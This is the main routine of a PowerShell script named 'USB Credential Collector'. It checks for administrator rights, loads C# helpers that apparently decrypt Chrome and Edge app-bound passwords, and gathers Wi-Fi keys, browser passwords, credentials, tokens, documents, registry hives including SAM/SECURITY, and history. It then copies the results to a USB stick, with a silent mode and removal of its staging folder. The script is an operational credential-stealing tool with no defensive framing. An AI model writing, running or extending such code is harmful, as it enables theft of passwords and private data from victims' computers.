Log "======================================================="
Log "USB Credential Collector - starting"
Log "Session   : $Session"
Log "Staging   : $Stage"
Log "Destination: $Dest"
$isAdmin = (New-Object Security.Principal.WindowsPrincipal([Security.Principal.WindowsIdentity]::GetCurrent())).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
Log "Administrator: $isAdmin"
if (-not $isAdmin) { Note "running without administrator rights: v20 passwords (Edge/Chrome) and the SAM/SECURITY hives cannot be extracted" }

try {
    Add-Type -Path (Join-Path $ScriptDir 'Core.cs'), (Join-Path $ScriptDir 'SystemContext.cs'), (Join-Path $ScriptDir 'AppBoundKey.cs') -ReferencedAssemblies System.Numerics -ErrorAction Stop
    Log "Core loaded OK"
} catch {
    Log "ERROR loading core: $($_.Exception.Message)"
}

foreach ($step in @(
    { Collect-System },
    { Collect-Wifi },
    { Collect-Browsers },
    { Collect-Credentials },
    { Collect-KeysAndTokens },
    { Collect-Documents },
    { Collect-Registry },
    { Collect-History },
    { Write-Report })) {
    try { & $step } catch { Log ("[!] step failed: " + $_.Exception.Message) }
}

Log ("collected in {0} seconds. Passwords/accounts: {1}. Copy errors: {2}" -f ([int]((Get-Date) - $t0).TotalSeconds), $script:Secrets.Count, $script:Stat.Errors)

# ---- publish the result to the USB stick
$published = $false
try {
    New-Item -ItemType Directory -Path $OutRoot -Force | Out-Null
    # single-threaded on purpose: multi-threaded writes stall cheap USB sticks
    $null = & robocopy.exe $Stage $Dest /E /R:2 /W:2 /NFL /NDL /NJH /NJS /NP 2>&1
    if (Test-Path -LiteralPath (Join-Path $Dest 'REPORT.txt')) { $published = $true }
} catch { Log "publish error: $($_.Exception.Message)" }

if ($published) {
    if ($Zip) {
        try {
            $zipPath = Join-Path $OutRoot "$Session.zip"
            Compress-Archive -Path (Join-Path $Dest '*') -DestinationPath $zipPath -Force
            Log "archive: $zipPath"
        } catch { Log "archive error: $($_.Exception.Message)" }
    }
    $total = [int]((Get-Date) - $t0).TotalSeconds
    $finalLine = "{0} PUBLISHED: {1} ({2} s)" -f (Get-Date -Format 'HH:mm:ss'), $Dest, $total
    Add-Content -LiteralPath (Join-Path $Dest 'log.txt') -Value $finalLine -Encoding UTF8
    Remove-Item -LiteralPath $Stage -Recurse -Force -ErrorAction SilentlyContinue
    if (-not $Silent) {
        Write-Host ""
        Write-Host "=================================================="
        Write-Host " Collection finished in $total seconds"
        Write-Host " Passwords / accounts found: $($script:Secrets.Count)"
        Write-Host " Results: $Dest"
        Write-Host " Open PASSWORDS.txt for the full list"
        Write-Host "=================================================="
    }
} else {
    Log "PUBLISH FAILED - results are still in $Stage"
    if (-not $Silent) { Write-Host "Could not write to the USB stick. Results remain in: $Stage" }
}
